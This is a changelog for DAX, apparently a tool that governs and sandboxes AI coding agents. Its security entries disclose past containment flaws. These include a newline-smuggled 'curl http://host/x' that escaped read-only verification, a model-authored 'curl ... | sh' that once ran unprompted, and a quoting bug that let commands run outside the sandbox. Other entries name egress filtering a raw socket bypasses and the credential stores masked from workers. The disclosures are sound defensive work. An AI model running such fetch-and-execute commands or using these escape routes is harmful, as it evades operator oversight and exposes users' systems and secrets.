# Changelog

All notable changes to DAX will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.0.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

No released changes since `v2.0.1`. Post-`v2.0.1` stabilization and Web refinement
work resides on unmerged branches (`integration/stabilization-2026-11`,
`feat/s2-worker-reconciliation`, `feat/ux01-experience`) pending independent
Tier-2 acceptance and release qualification. See [DAX Status](./docs/DAX_STATUS.md).

## [2.0.1] - 2026-10-08

Published: [DAX 2.0.1](https://github.com/ShaileshRawat1403/dax/releases/tag/v2.0.1).

- Retire native Claude subscription OAuth sign-in, token refresh and request
  identity rewriting; remove its unused duplicate adapter. API keys, legacy
  API-key provider IDs and the official Claude Code CLI worker remain supported.
  Stored credentials are preserved, and diagnostics explain the retired lane.

- Windows native ledger lock acquisition handles bounded delete-pending/sharing
  contention without stealing locks, suppressing ledger IO errors or treating
  denied access as permission to write. The original intermittent operation/handle remains unidentified; existing 2.0.0 assets are unchanged.

## [2.0.0] - 2026-10-08

Published 2026-10-08: [DAX 2.0.0](https://github.com/ShaileshRawat1403/dax/releases/tag/v2.0.0).

### Migration

- HTTP mutations and terminal WebSocket control require configured operator Basic
  credentials, including on loopback. Set `DAX_SERVER_PASSWORD` and optionally
  `DAX_SERVER_USERNAME`; passwordless HTTP is read-only. The private in-process
  TUI path remains available. Actor names remain audit labels, not verified people.
- Project memory/settings approval must use the protected exact-digest review
  endpoint; generic run approval/denial cannot decide those candidates.
- Reauthenticate issuerless historical MCP credentials. Pre-registered clients
  must specify `oauth.expectedIssuer` from their trusted authorization-server
  configuration; add/debug now preserve it and authentication status reflects
  whether credentials are usable.
- Do not open new journals with v1.5.0. Preserve old state/backups and use the
  matching newer binary; historical records are not silently migrated.
- Reviewed execution remains an explicit compiled generic-run opt-in. Unsupported
  plugin/local-MCP/worker/verifier bindings remain blocked. Legacy V1/no-contract
  behavior is explicit compatibility, not reviewed V2 grant enforcement.

### Added

- Governed task delegation now records run-owned parent/child session provenance,
  the resolved agent, and fresh-versus-resumed dispatch intent before the child
  prompt begins. Replay reports incomplete historical coverage explicitly.
- Governed `SessionProcessor` output now records a durable lifecycle and
  commitment-only text provenance for ordinary turns and compaction summaries.
  Provider retries, interrupted parts, stable terminal codes, exact delegation
  sources, reported usage, and per-session cutover coverage replay without
  retaining assistant text or previews. Unsettled captured messages block native
  output acceptance and both run and workflow completion.
- Governed provider dispatches now record commitment-only provenance for DAX
  instruction contributions, provider options, and tool definitions at the
  provider-adapter boundary. Per-session cutover markers, contiguous dispatch
  ordinals, exact assistant-settlement bindings, and supplied-versus-effective
  source attribution replay without retaining instruction or conversation text.
- The same governed dispatch boundary now records an ordered commitment-only
  partition of instruction and context atoms. Replay recomputes the shared
  manifest digest and exact complement, while typed media canonicalization,
  opaque locations, per-session cutover coverage, and fail-closed settlement
  avoid retaining conversation, tool-name, or binary payload content.
- Governed compaction now binds the active message prefix and summary identity
  before dispatch, then durably records either terminal non-adoption or an
  atomic replacement boundary linked to the settled assistant and final
  provider-input commitments. Replay reconstructs boundaries without retaining
  summary text; continuation verifies the stored summary against its commitment.

- Compiled known-image generic runs can explicitly opt into operator-reviewed
  V2 capability grants through the protected run API. Exact proposal approval,
  immutable publication, activation and explicit start precede provider/tool
  dispatch; incomplete, changed or unreadable authority refuses execution.
  Existing V1 and no-contract behavior remains explicit compatibility, with
  record-only/no-contract lookup rather than invented reviewed grants.
- Shared resolution enforces reviewed native tools, batch leaves, delegation,
  session actions and acknowledged remote MCP against the selected executor's
  capability and exact binding. Durable denials precede effects; failure to
  persist a decision also refuses dispatch. Unsupported workflow, worker and
  verification requirements are refused rather than falling back to another
  executor. Approval alone does not start a run.
- Scope-owned run/project journals now share append, locking, envelope validation
  and replay machinery. Project facts can be proposed, inspected and approved
  through protected exact-digest operator routes before promotion, supersession
  or retirement. Fresh sessions consume active approved memory/conventions;
  retained source-run references are provenance, not duplicate authority.
  Historical SQL settings require explicit reviewed adoption; old rows are not
  automatically promoted into project authority.
- Live session activity is separate from durable run lifecycle status. An idle
  conversation can leave a run open; a successor is a fresh reviewed authority
  rather than copied permission from a legacy or completed run.
- Grant implementation bindings now say how far they are attested. Only a
  compiled DAX binary is exact, bound by the bundle in its running image. A
  remote MCP server is the one external exception, granted only with the
  operator's explicit acknowledgement. Source runs, plugins, local MCP servers,
  workers and verification commands cannot be bound. Local MCP servers now start
  from the executable resolved with their own configured PATH and directory.
- The run journal now proves a reviewed run's publication and activation by
  itself, and tool dispatch for an activated reviewed run is enforced against
  its published contract and the bindings verified at activation. Activation
  refuses runs that need a worker or required verification before any effect.
  Dispatch additionally requires a known compiled image and explicit start;
  source and unknown images remain refused.
- Action paths (attachments, template references, command and operator shell,
  fixed workflow phases, MCP reads) are enforced the same way for an activated
  reviewed run, before any effect. Other runs keep the isolated record-only path.
- `ask` grants in an activated reviewed run wait for a named operator's approval
  of exactly that grant, capability, contract and binding; "always" remembers
  only that tuple. Records `capability_grant_ask` approvals and
  `grant_ask_remembered`, which earlier binaries reject.
- Delegation grants in reviewed runs name the agents the operator approved; a
  task is allowed only for one of them and its child must start as exactly
  that agent.
- MCP resource reads and prompt fetches in an activated reviewed run are decided
  under a v2 identity that commits to the server without recording the item, so
  a source grant can cover them. v1 identities are unchanged elsewhere and are
  never covered by a source grant.

### Changed

- Context/action dispatch validates its session storage owner and any explicit
  governing contract before entering legacy compatibility. Missing or malformed
  governing references refuse effects; valid v1 shadow-record failures remain
  isolated and do not introduce an execution denial.

- Task-graph operator dispatch now consults shared reviewed authority before
  executor effects, including inherited child authority. Unsupported graph
  executors are durably denied in activated reviewed runs; missing session or
  governing-contract data cannot restore legacy execution. Explicit legacy
  no-contract graphs retain their existing behavior. New `operator_graph`
  resolution records require this event vocabulary; older binaries reject them.

- **A tool can no longer take over a built-in by sharing its name in a governed
  session.** A contract names tools by alias, and the alias of a built-in now
  means that built-in. A plugin, custom tool or MCP tool called `read` is not
  selected under a contract that allows `read`; the built-in is. Give such a tool
  its own name. Where the dispatch wrapper asks for permission and such a tool
  is still selected, it is asked under `plugin:<name>` or `mcp:<name>` rather
  than the built-in's permission. Dispatch outside a governed run does not ask
  there for plugin tools, and that is unchanged.
- **The `!` shell respects a governed session.** In a session that has a governing
  contract, a shell command the operator types is refused when the contract does
  not allow `shell` or a permission rule denies it. Sessions with no contract are
  unchanged.

### Security

- Upgrade the MCP SDK to the issuer-binding security fix and preserve issuer
  metadata in DAX's OAuth credential storage. Issuerless historical credentials
  are preserved but not reused; remote OAuth requires a new sign-in. Pre-registered
  clients must configure `oauth.expectedIssuer` with their authorization server's
  URL. DAX never infers that trust from the MCP server's discovery response.

- **Workspace trust now covers a repository's tool files.** `.dax/tool` and
  `.dax/tools` files were imported the first time tools were discovered, in a
  worktree the operator had never trusted, so a cloned repository could run code
  with the operator's full access. They are now withheld with the repository's
  plugins, local MCP servers and dependency installs until `dax trust` approves
  them. Approval is bound to each file's path and content, including helper files
  beside the tools: adding, editing or removing one withholds that project's
  tools until it is reviewed again. A tool folder or file that cannot be read
  withholds the project's executable configuration and cannot be approved. Tools
  in the operator's own global, home and `DAX_CONFIG_DIR` directories load as
  before.
- **A trusted repository's plugin files are now approved by content.** Workspace
  trust identified a project's local plugin file by its path, so an approved
  plugin could be edited and would run without asking again. Plugin files under
  `.dax/plugin` and `.dax/plugins`, and local files a project config names as
  plugins, are now bound to their content and checked again immediately before
  they are imported. Package plugins are still identified by name and version.
- **Approved project code is the code that runs.** A module stays cached for the
  life of the process, so approving an edited project tool or plugin used to
  leave the earlier version running in a long-lived process. When approved
  content differs from what the process already loaded, that project's tools or
  plugins are now rejected with a restart-required error until DAX is restarted.

### Compatibility

- Reviewed runs record `grant_review_published`, `grant_review_activated` and
  `enforced` capability resolutions, which earlier binaries reject. Such runs
  are created only by tests.
- A run under grant review carries an `approval_requested` event with a
  `contractGrantSubject`, which earlier binaries reject. Such runs are created
  only by tests.
- Governed runs now append a record-only `capability_resolution_recorded` event
  beside tool invocations and operator shell commands. A journal containing it
  cannot be read by an earlier binary, including the published v1.5.0; keep
  development journals with their development binary. Earlier journals are
  unaffected.

- A trust record written before file content was covered stays valid for a
  worktree with no project tool files and no local project plugin files. A
  worktree that has either is withheld as a whole until `dax trust` is run
  again: an earlier record never approved a tool file, and approved a plugin
  file only by its path.

- New canonical runs use explicitly run-owned v2 envelopes. Existing v1 journals
  and interrupted v1 initialization recipes retain v1; a new initialization
  records its version durably before publishing genesis. Mixed-version logs or
  conflicting initialization recipes require recovery and are never rewritten
  automatically. Older binaries, including the published v1.5.0, cannot read
  these v2 journals; keep development journals with their development binary.
- Built-in task-graph operators now resolve strict descriptive identity at graph
  dispatch. Git actions remain distinct; a custom operator claiming a built-in
  type, an unknown Git action, or a duplicate registration rejects before that
  executor runs. Caller-registered non-built-in operators remain unenrolled and
  keep their prior execution behavior. No capability grants or existing approval
  decisions change.
- Loader-backed plugin tools now carry private descriptive executor identity.
  Native/plugin override selection and unenrolled `register(tool)` remain
  compatible. Ambiguous dynamic aliases, including legacy-custom collisions and
  cross-family MCP overlays, fail before the offered table is published instead
  of silently overwriting an executor. Changed or stale bindings fail without
  retargeting execution. This adds no grants, new event types or historical
  executor attestation.
- DAX-adapted MCP tools now bind private descriptive identity to their connected
  client and captured call method. Raw/sanitized alias collisions reject instead
  of overwriting. Changed, disconnected or stale bindings cannot redirect a
  prepared call after approval. Ordered discovery also protects SDK validation
  caches. Existing contracts, permissions and unenrolled custom registration keep
  their semantics; this is not universal MCP execution enforcement.
- The run-event vocabulary remains fail-closed. Older DAX binaries do not know
  `delegation_recorded`, `assistant_recording_started`, or
  `assistant_message_recorded`, `prompt_recording_started`, or
  `prompt_contribution_recorded`, `context_recording_started`, or
  `context_contribution_recorded`; they reject logs containing those events
  instead of projecting partial history. Prompt commitments carrying the v2
  provider-input partition are likewise not readable by older binaries. Older
  binaries also reject the new compaction recording, attempt, close, and
  replacement events. Historical unmarked sessions keep legacy filtering with
  explicitly unavailable compaction coverage; marked sessions fail closed on
  interrupted attempts or summary-content mismatch.

## [1.5.0] - 2026-09-20

### Added

- `dax worker doctor` reports worker prerequisites without validating credentials
  or logging in. Version probes have a bounded timeout.
- Gemini workers use isolated per-run state and require `GEMINI_API_KEY`, excluding
  ambient Google authentication selectors before starting a governed run.

### Fixed

- Session summary and inspection integration tests use isolated persisted
  fixtures and run on fresh profiles; missing data fails instead of skipping.

- Shell tools, operator commands and command snippets no longer directly inherit
  DAX operator credentials, authenticated API URLs, inline configuration or
  Infisical bootstrap variables. Filtering follows environment hooks and handles
  case variants; it does not provide isolation from arbitrary same-user code.
- Malformed network requests without a usable Host/absolute URL fail closed with
  HTTP 400 instead of an internal server error.


- Session reads reject mismatched storage identity and contradictory governing
  pointers before execution. A pending or initialized root cannot borrow another
  root through mutable session metadata; genuine derived inheritance remains.

- Explicit session references in the SDLC verification API now resolve governing
  authority before metadata inspection or command launch. Unsupported reviewed
  verifier bindings and missing references fail closed; unscoped operator CLI
  checks and valid v1 compatibility remain available. `ses`-prefixed correlation
  labels now require a real session/project context.

- Update locked proxy-addr and Seroval dependencies for published high/critical
  advisories while retaining the existing dependency audit threshold.

- TaskTool allocates a new child prompt after forked history so the child selects
  its actual instruction, and omits unspecified model metadata so completed
  inherited-model delegations pass JSON result validation.

- TUI startup waits for its worker to install the RPC handler before sending
  initial requests, preventing a blank screen. Worker errors reject callers, and
  missing startup readiness times out instead of waiting indefinitely.
- Contract replacement and canonical authority establishment now share the run's
  filesystem lock, preventing a concurrent rewrite from changing a governing contract.
- Interrupted event-authority initialization can recover its first event from a
  persisted intent without weakening verification or enforcement settings. Retries
  are idempotent; conflicting settings and corrupt recovery evidence are rejected.
  Older marker-only partial records without an initialization intent remain blocked.
- Test discovery is scoped to `./packages`, so ignored caches or copied projects
  cannot silently join the suite. Regression coverage includes the ignored canary
  and cross-process contract locking; the two closed integrity gaps are unwrapped.

### Documentation

- Preserve the reviewed claims/evidence pack and ownership handover, with corrected
  toolchain and test-discovery evidence. The public `v1.4.0` claims remain frozen.

## [1.4.0] - 2026-09-13

### Added

- **Governed Antigravity worker.** `dax worker run antigravity --model <slug> -- "<task>"` runs the
  official Antigravity CLI (`agy`) as a governed worker, for individual Google AI subscribers now that
  the consumer Gemini CLI service has ended. The model must be one that `agy models` lists for the
  signed-in account, and it is recorded in the execution contract. AGY keeps its own login; DAX never
  imports its credentials.
- **Governed AGY account conversations.** `/models` lists the account's models under **AGY governed
  agent**, and the first message in a session starts one governed attempt in a disposable checkout,
  inside DAX's sandbox and egress proxy. The conversation stays live while you think, bounded only by
  the execution contract timeout, and the model stays fixed for the attempt. `/agy` offers **Finish and
  review** - DAX then computes the diff, runs its own verification and asks for canonical approval -
  and **Stop conversation**. AGY-reported tool activity is shown as one muted line per turn and never
  counts as verification evidence. An attempt that ends is sealed with its recorded reason and is
  never replayed; if its DAX backend stops, the AGY process group is reaped, including under dash on
  Linux.
- **Current OpenAI models.** GPT-6 Astra and the GPT-5.6 family (`gpt-5.6`, `-sol`, `-terra`, `-luna`)
  are available with their 1.05M-token context and supported reasoning efforts up to `max`, including
  over a ChatGPT subscription when live model discovery is unavailable. Retired subscription models
  (GPT-5.1 through GPT-5.4, except `gpt-5.3-codex-spark`) no longer appear.

### Fixed

- TUI: model picker content no longer overflows its dialog, and the canonical authority header keeps
  its rows separate at narrow widths.

### Changed

- **The session stream is readable.** Narration was rendered in `textMuted` with the terminal `DIM`
  attribute on top, which measures 2.2:1 against the default theme - below even the large-text floor -
  and only the newest row got full-strength text, so scrolling back through a session meant reading
  dimmed prose. `DIM` is gone from the stream and history keeps the same weight as the live row.
- One indent scale, so the phase rail no longer sits a column left of everything it contains; one
  duration formatter, so the same run no longer reports both `1m 5s` and `1m 05s`; one status
  vocabulary, replacing four dot glyphs, two crosses and two ellipses, with approval outcomes sharing
  ✓ and ✗ deliberately. The turn separator draws a rule instead of rendering an empty box.
- The footer drops a divider that was invisible at 1.03:1 and three of the four border columns each
  key hint spent on a nested keycap, and labels plan mode `PLAN` - the name the agent, the command and
  the permissions all use - instead of `CHAT`. Sixteen fractional layout values resolved to whole
  cells; a character grid has no halves.
- Each semantic colour has its own hue. Four roles in the default theme sat within 1.28 of each other,
  so hue could not distinguish a heading from a link from a type. The `dax` theme's body text (3.67:1)
  and error text (4.31:1) now clear 4.5:1.
- The wordmark is drawn in the brand's violet-to-blue ramp rather than flat grey, and the dead
  two-tone renderer behind it is gone.

### Fixed

- Building the stream no longer costs quadratic time: `suppressHeader` was computed by handing every
  row the whole item array and scanning backwards from its own index, and is now one pass in the builder.

### Changed

- **Type-aware lint rules are on.** The config used typescript-eslint's `recommended`, not
  `recommendedTypeChecked`, so every rule needing type information was off - including the family
  that catches this codebase's actual mistakes. `no-floating-promises`, `no-misused-promises`,
  `await-thenable` and a `no-restricted-imports` guard on `child_process` now run and surfaced 191
  existing violations (148 floating promises, 37 `await` on non-thenables, 6 direct `child_process`
  imports). Those are recorded in the suppressions ratchet so no *new* ones can be added; they are
  tracked debt, not fixed. 82 of them are in `server/`, `session/`, `governance/`, `tool/`, `shell/`,
  `mcp/`, `plugin/`, `worker/` and `execution/`.
- `noImplicitOverride`, `noFallthroughCasesInSwitch` and `verbatimModuleSyntax` are enabled - each
  was free. `noUncheckedIndexedAccess` and `exactOptionalPropertyTypes` are not: they surface 615 and
  460 existing errors, so each is its own piece of work rather than a config edit.

### Fixed

- **Evidence digests were locale-dependent.** The canonicalizer sorted object keys with
  `localeCompare` - locale-aware collation, not the lexicographic order the shared Flowright schema
  specifies - and record ordering tie-broke the same way on mixed-case base62 ids, which decides the
  `prevDigest` chain. The published `evidenceDigest` therefore depended on the machine's locale and
  ICU version and could not be reproduced by the other side of the contract. Both now sort by code
  point. Digests computed before this fix on a non-C locale may differ.
- **Every run event minted in the same millisecond shared an id.** `createEvent` built its uniqueness
  suffix with `.toString(36).slice(2, 11)` on a counter, which returns an empty string until the
  counter passes 1296.
- **A caller could overwrite run-event identity.** `run-gateway.appendEvent` spread the caller's
  object last, so `eventId`, `sequence`, `cursor`, `runId` and `timestamp` - the fields ordering and
  replay depend on - could be supplied from outside.
- The TUI entrypoint used an async Promise executor, so a failure during startup was swallowed and
  the process hung with no diagnostic instead of reporting the error.
- `lazy` existed twice with different behaviour, and both copies were imported from inside the same
  package. There is now one implementation.

### Security

- **The audit trail is now tamper-evident.** `dax audit` reads the `pm_rao_event` table, which was a
  plain SQLite insert with no chaining - one `UPDATE` and the doctored history read back clean. Every
  event now carries the hash-chain link that `crates/dax-ledger` defines, computed in TypeScript so
  it works without the Rust sidecar, and cross-checked against the Rust implementation by a pinned
  vector in both test suites. `dax verify audit` recomputes the chain and reports where it breaks.
  Events written before this change have no digests: they are reported as unchained rather than
  back-filled, because inventing chain history for records that were never chained would forge the
  trail. The hash-chained ledger crate that shipped with no production caller is what backs it.
- The ledger's own crate no longer leaves its timestamp outside the hash, appends under an exclusive
  lock so two concurrent writers cannot brick the chain, and creates its files 0600.

- **Sandbox wrappers no longer build a shell string.** Every provider assembled an argv array and
  then joined it with spaces, so the result was re-parsed by the outer shell: the model-controlled
  working directory was interpolated unquoted, and the seatbelt wrapper escaped only `"`, so a
  backslash before a quote ended the argument early and the rest ran *outside* `sandbox-exec`. The
  layer meant to contain a command was itself the injection sink. `wrap()` now returns argv and a
  sandboxed run is spawned directly. The seatbelt invocation was also malformed - the working
  directory sat where `sandbox-exec` expects the program - so strict sandboxing could not run at all.
- **Read-only verification mode could be escaped with a newline.** The whitelist split commands on
  `\s+`, so `npm test\ncurl http://host/x` parsed as `npm` with the arguments `curl` and a URL, both
  of which passed the safe-target check. It was then executed with `shell: true`, where the newline
  is a command separator. Separators are now refused outright and argument splitting no longer treats
  a newline as whitespace.

- **Workspace trust: a repository's executable configuration no longer runs on sight.** Opening a
  repo and running `dax` used to execute whatever it declared: `.dax/plugin/*.ts` was imported and
  every export called with `Bun.$` and an authenticated SDK client, `plugin` entries were installed
  from npm and imported, local `mcp` servers were spawned, and `bun install` ran the repo's install
  scripts. None of it prompted, and the `plugin` array was concatenated across config sources so a
  user's own config could not remove a project entry. Project-scoped plugins, local MCP servers and
  dependency installs are now withheld until the operator runs `dax trust`, and the decision is bound
  to a digest of exactly what was withheld - adding a plugin to a trusted repo asks again. Global,
  managed and user configuration are unaffected. `dax trust revoke` withdraws it.
- **Local MCP servers no longer inherit the whole environment.** DAX harvests `.env` files from every
  ancestor directory into its own environment, so spreading `process.env` handed every provider API
  key and project secret to any server the configuration named. Child processes now get only the
  variables a process needs to start; anything else is declared in that server's own `environment`
  block. **Breaking:** an MCP server that relied on an inherited credential must now declare it.

- **`POST /pty` no longer accepts a command, arguments or an environment.** A PTY exists to give the
  operator an interactive shell; accepting those over HTTP made it unattended remote execution with a
  caller-controlled environment. The shell is always the operator's own and `cwd` must resolve inside
  the project. **Breaking:** those three fields are ignored.
- **`POST /experimental/worktree` no longer accepts `startCommand`.** It was handed to `bash -lc`.
  Configure `commands.start` on the project instead. **Breaking:** the field is removed.
- **Configuration writes require the operator.** `PATCH /global/config`, `PATCH /project/:projectID`
  and worktree creation all end in something DAX later executes - an MCP server `command`, a project
  start script. They now accept only the in-process interface or an authenticated HTTP client, and
  are refused outright when no server credential is configured.

- **The default permission ruleset no longer grants everything.** The shipped default began with
  `"*": "allow"`, so `shell`, `edit` and every tool contributed by an MCP server resolved to `allow`
  and the approval surface never appeared: a model-authored `curl http://host/x | sh` executed with
  no prompt. Permissions are now enumerated deliberately and `PolicyEngine.evaluate` falls back to
  `ask`, so anything unlisted - including a permission added to DAX later - requires approval.
  Approval is spent on execution (`shell`), on egress (`webfetch`, `websearch`, `codesearch`), and on
  leaving the worktree (`external_directory`); reads and in-worktree edits stay quiet.
  **Breaking:** operators who relied on the implicit allow will now see prompts. Configure
  `permission` in `dax.json` to restore specific grants - an explicit rule still wins over the default.
- `webfetch` and `websearch` were assigned a *file path* ruleset, so every URL matched its `"*": "allow"`
  entry and the egress gate could never fire.

### Known Limitations

- An AGY attempt belongs to the DAX backend that started it. The local TUI hosts that backend, so
  quitting it ends the attempt; run `dax serve` and connect with `dax attach <url>` to keep AGY
  running while clients come and go. There is no resume.
- After a DAX backend is killed abruptly, its AGY attempt shows as running until the next prompt,
  finish or stop in that session, or until `dax recover`.
- AGY governed conversations are unavailable on native Windows.

## [1.3.0] - 2026-08-14

### Added

- **Per-host network egress allowlisting for governed workers**: a governed worker's outbound network is confined to its provider's API host allowlist by a loopback forward proxy (HTTP CONNECT plus plain-HTTP). Filtering is on by default; the allowlist is the provider defaults (`api.anthropic.com`; `api.openai.com` and `chatgpt.com`; Google endpoints) plus any host named by the provider base-URL env and any `--allow-egress <host>` the operator adds. `--no-egress-filter` is the escape hatch and stamps the run `unconfined` in its receipt. Refused connections are recorded as `worker_egress_denied` evidence. Enforcement is cooperative: it binds a worker that honors the injected proxy env; a worker that opens a raw socket is not stopped, which needs kernel-level per-host filtering and is the documented residual. This fulfills the 1.2.0 "next hardening step".
- **`dax start`**: a plain-language setup front door that turns `dax doctor` readiness into actionable next steps, aimed at non-developer onboarding.
- **RAO evidence receipts**: `RAOAdapter.toRAORunState` populates `evidence` from what the run actually recorded — completion proof, DAX-run verification receipts, and mutation-ledger receipts — each referencing real ledger receipt ids. A run that recorded nothing verifiable returns an empty list rather than a placeholder receipt.

### Fixed

- Governed Codex runs on macOS. The worker sandbox now lets the CLI write its own provider-state dir (`$CODEX_HOME` or `~/.codex`; `~/.claude` and `~/.gemini` for the other workers), which the CLI needs at init; without it Codex could not initialize its app-server under Seatbelt. Repo writes stay confined to the checkout.
- Governed Codex applies its edits. DAX runs the Codex worker under DAX's own isolation and approval only (`codex exec --dangerously-bypass-approvals-and-sandbox`) instead of letting Codex nest a second sandbox inside DAX's; the nested sandbox silently produced empty diffs. This mirrors the existing Claude Code `acceptEdits` decision — DAX owns isolation and the approval gate, so the worker's own gates are redundant.
- TUI: recent-run tips wrap instead of overflowing, and a failed run shows why it ended (its terminal reason) on the home screen rather than only inside the evidence ledger.

### Security

- Governed worker reads are confined away from credential stores. Seatbelt `(deny file-read* ...)` rules and bubblewrap `--tmpfs` / `--ro-bind-try /dev/null` masks hide `~/.ssh`, cloud credentials (`~/.aws`, `~/.config/gcloud`, `~/.config/gh`), `~/.gnupg`, Docker/Kubernetes configs, keychains, and browser profiles, along with file secrets (`.netrc`, `.git-credentials`, `.npmrc`, `.pypirc`, cargo credentials). The worker's own config (`~/.codex`, `~/.claude`, `~/.gemini`) and the disposable checkout stay readable, so provider auth and the DAX-computed diff are unaffected. This supersedes the 1.2.0 limitation noting workers "permit host reads": general toolchain reads remain allowed, credential stores do not.

### Known Limitations

- Egress filtering is cooperative: it confines a worker that honors the injected proxy env, not one that opens a raw socket. A stronger boundary needs kernel-level per-host filtering (or a container/VM) and is deferred.
- Governed external workers remain unavailable on native Windows; run inside WSL2, where bubblewrap isolation applies. Built-in workflows and the standard CLI stay cross-platform.
- Codex authenticating through a ChatGPT (non-API-key) account reaches `chatgpt.com`; content-heavy tasks may additionally need `--allow-egress` for OpenAI content-storage hosts, whose names are region-specific.

## [1.2.0] - 2026-07-12

### Added

- **Governed external workers (BYOA)**: `dax worker run` can invoke Claude Code, Codex CLI, or Gemini CLI through an explicit `worker_run` workflow. DAX owns the disposable checkout, Git-derived diff, scope enforcement, verification, evidence, and approval gate.
- **Pre-run veto card**: operators see task, risk, write scope, forbidden paths, verification commands, field provenance, and active isolation before a run is created.
- **DAX-owned worker verification**: declared checks execute before review with network denied. Failed, missing, unsafe, or crashed checks block the run and emit verification receipts.
- **Flowright capability contract**: DAX exposes invoke, receipt, and delegated-approval surfaces for governed capability calls without duplicating run authority.
- **RunLedger evidence export**: DAX run evidence can be exported through the versioned `runledger.evidence.v0` boundary.

### Changed

- `dax doctor` checks configured provider lanes instead of unrelated optional providers and reports governed-worker isolation readiness separately.
- Worker CLI polling now shows live phase progress and finishes with executable approval, denial, and inspection commands.
- Release packaging owns cross-platform optional dependency installation, so local and GitHub release builds follow the same path.
- Project-memory SQLite connections use a busy timeout, preventing concurrent DAX processes from failing during WAL recovery.
- Approval commands and session inspection recover the canonical approval state
  across CLI process restarts instead of presenting conflicting legacy counts.
- Google Code Assist auth rejects an unresolved companion project with an
  actionable reauthentication error instead of issuing requests as `default`.

### Security

- Governed workers fail closed unless macOS Seatbelt or Linux bubblewrap passes a live isolation probe. Worker writes are confined to the disposable checkout and temporary storage.
- Verification preview output is redacted before persistence; evidence receipts retain a digest of the exact original check result.
- Dependency updates remove all known high-severity advisories present at the start of this release pass. Five transitive advisories remain (three moderate, two low) and are documented below.

### Known Limitations

- Governed external workers are unavailable on Windows. Built-in DAX workflows and the standard CLI remain cross-platform.
- Worker execution needs provider network access and does not yet enforce per-provider hostname allowlists. Verification runs with network denied.
- Worker profiles confine writes but permit host reads needed by coding agents. Use a container or VM for a stronger confidentiality boundary.
- Remaining dependency advisories are transitive through OpenTUI, Stryker/ESLint, AI SDK utilities, and documentation/OpenAPI tooling. None are high severity; major dependency migrations are deferred until compatibility work is complete.

## [1.1.2] - 2026-05-16

### Security

- **Dependency hardening**: Reduced known vulnerabilities from 87 (1 critical, 37 high, 44 moderate, 5 low) to 1 (moderate). The remaining advisory affects `file-type` via the TUI library and requires a `@opentui/core` major bump tracked for 1.2.0.
- **Critical fix — protobufjs arbitrary code execution** (GHSA-xq3m-2v4x-88gg): patched via override; reaches DAX through `@opentelemetry/sdk-node`.
- **MCP SDK cross-client data leak** (GHSA-345p-7cg4-v4c7): `@modelcontextprotocol/sdk` bumped from 1.25.2 to ^1.26.0.
- **Hono auth bypass + serveStatic arbitrary file access** (GHSA-3vhc-576x-3qv4, GHSA-f67f-6cw9-8mq4, GHSA-q5qw-h33p-qvwr): `hono` pinned to ^4.12.18 via overrides.
- **Seroval RCE / prototype pollution** (GHSA-3rxj-6cgf-8cfw, GHSA-hj76-42vx-jwp4): pinned to ^1.5.4 (reaches DAX via `solid-js`).
- **Axios prototype pollution + header injection** (GHSA-pf86-5x62-jrwf, GHSA-6chq-wfr3-2hj9): pinned to ^1.15.2 via overrides.
- **OpenTelemetry Prometheus exporter process crash** (GHSA-q7rr-3cgh-j5r3): `@opentelemetry/*` bumped from 0.213.x to ^0.217.0.
- Additional overrides applied to `minimatch`, `path-to-regexp`, `picomatch`, `undici`, `fast-uri`, `flatted`, `lodash`, `defu`, `fast-xml-parser`, `fast-xml-builder`, `brace-expansion`, `follow-redirects`, `tmp`, `diff`, `ajv`.

### Added

- **Rust ledger sidecar** (`dax-ledger`): canonical event-log surface for deterministic replay receipts.
- **Rust structural indexer sidecar** (`dax-indexer`): structural relevance scoring now drives intent planning.
- **Verification harness** (`dax verify`): single command produces a proof bundle covering replay, policy, and audit determinism.
- **Smoke eval ladder gates releases**: `bun run eval:smoke` is now part of the release-verify path, blocking ship on regressions.
- **Runtime pane** with sandbox status surface, including evidence ledger and throttle-state language.
- **dax-ui interaction contract + state resolver**: header, footer, inspector, and operator-mode pane now consume a single environment projection. Attention-state changes drive inspector auto-open instead of ad-hoc triggers.
- **Box-drawing table renderer** applied to session and approval CLI output.

### Changed

- **Runtime guard now pauses and awaits approval** on policy violation instead of failing fast. Pending approval expires correctly on timeout and the listener is properly unsubscribed.
- **Rust path classification** is integrated end-to-end with the policy engine, including sensitive-path approval checks.
- **Codex plugin model discovery is dynamic**: no more hardcoded version list; `gpt-5.4` / `gpt-5.5` subscription models now resolve correctly and the filter pattern is fixed.
- **Prompt formatting** for summary and explainer responses now uses top-tier markdown layout.
- **Internal logging consolidated**: stray `console.*` calls in `plugin/gemini.ts`, `session/persist-state.ts`, and `skills/registry.ts` now flow through the `Log` API.

### Fixed

- **Approval flow end-to-end**:
  - `deny` now actually denies (no longer falls through to allow).
  - `Permission.reply` accepts `apr_*` IDs.
  - Pending-approval source of truth unified across every UI surface.
  - Specific echo, hold window, and auto-close polish in the approval card.
  - RAO pane: stable item refs, reason in title for generic permissions, TDZ crash fixed.
  - Approvals store hardened against TOCTOU and idempotency bugs.
- **Governance**: `.env` and secrets are now gated across every discovery and content tool, not just edit paths.
- **run-gateway**: canonical approvals now bridge to live permissions.
- **ripgrep**: cleanup of extracted archive tolerates ENOENT.
- **runtime-pane**: uses `sdk.fetch` instead of native fetch to avoid `dax.internal` failure.
- **TUI**: approvals pane stable; 401 surfaces a re-auth path.
- **dax-ui**: intervention label corrected; transcript is now narration-only; orphaned state-display calculations removed.

### Developer Experience

- **Skill roster expanded from 7 to 19**. New audit-and-review skills covering CI/CD, infra/release operations, and agentic-AI surfaces:
  - **CI/CD family**: `ci-cd-audit`, `release-pipeline-audit`, `gh-actions-security`
  - **DevOps family**: `deploy-readiness`, `observability-audit`, `incident-runbook`, `db-migration-review`
  - **Agentic/AI family**: `prompt-audit`, `agent-config-audit`, `tool-use-review`, `agentic-loop-audit`, `eval-suite-audit`
- **Shared skill output contract** (`docs/skills/OUTPUT_CONTRACT.md`): impact-ordered finding tables with a five-level severity ladder. All new skills reference it from their own `Output contract` section, so updates propagate centrally.
- **Branch-hygiene enforcement, three layers**:
  - Written rule in `AGENTS.md` + a new `CLAUDE.md` entry point — agent-agnostic, committed
  - Portable git `pre-commit` hook in `.githooks/pre-commit` — refuses commits on `main`/`master`; opt-in per clone via `git config core.hooksPath .githooks`; `DAX_ALLOW_MAIN_COMMIT=1` bypass for already-reviewed release merges
  - Personal Claude Code `PreToolUse` hook (in the gitignored `.claude/settings.local.json`) that blocks `Edit`/`Write` on protected branches

### Known Limitations

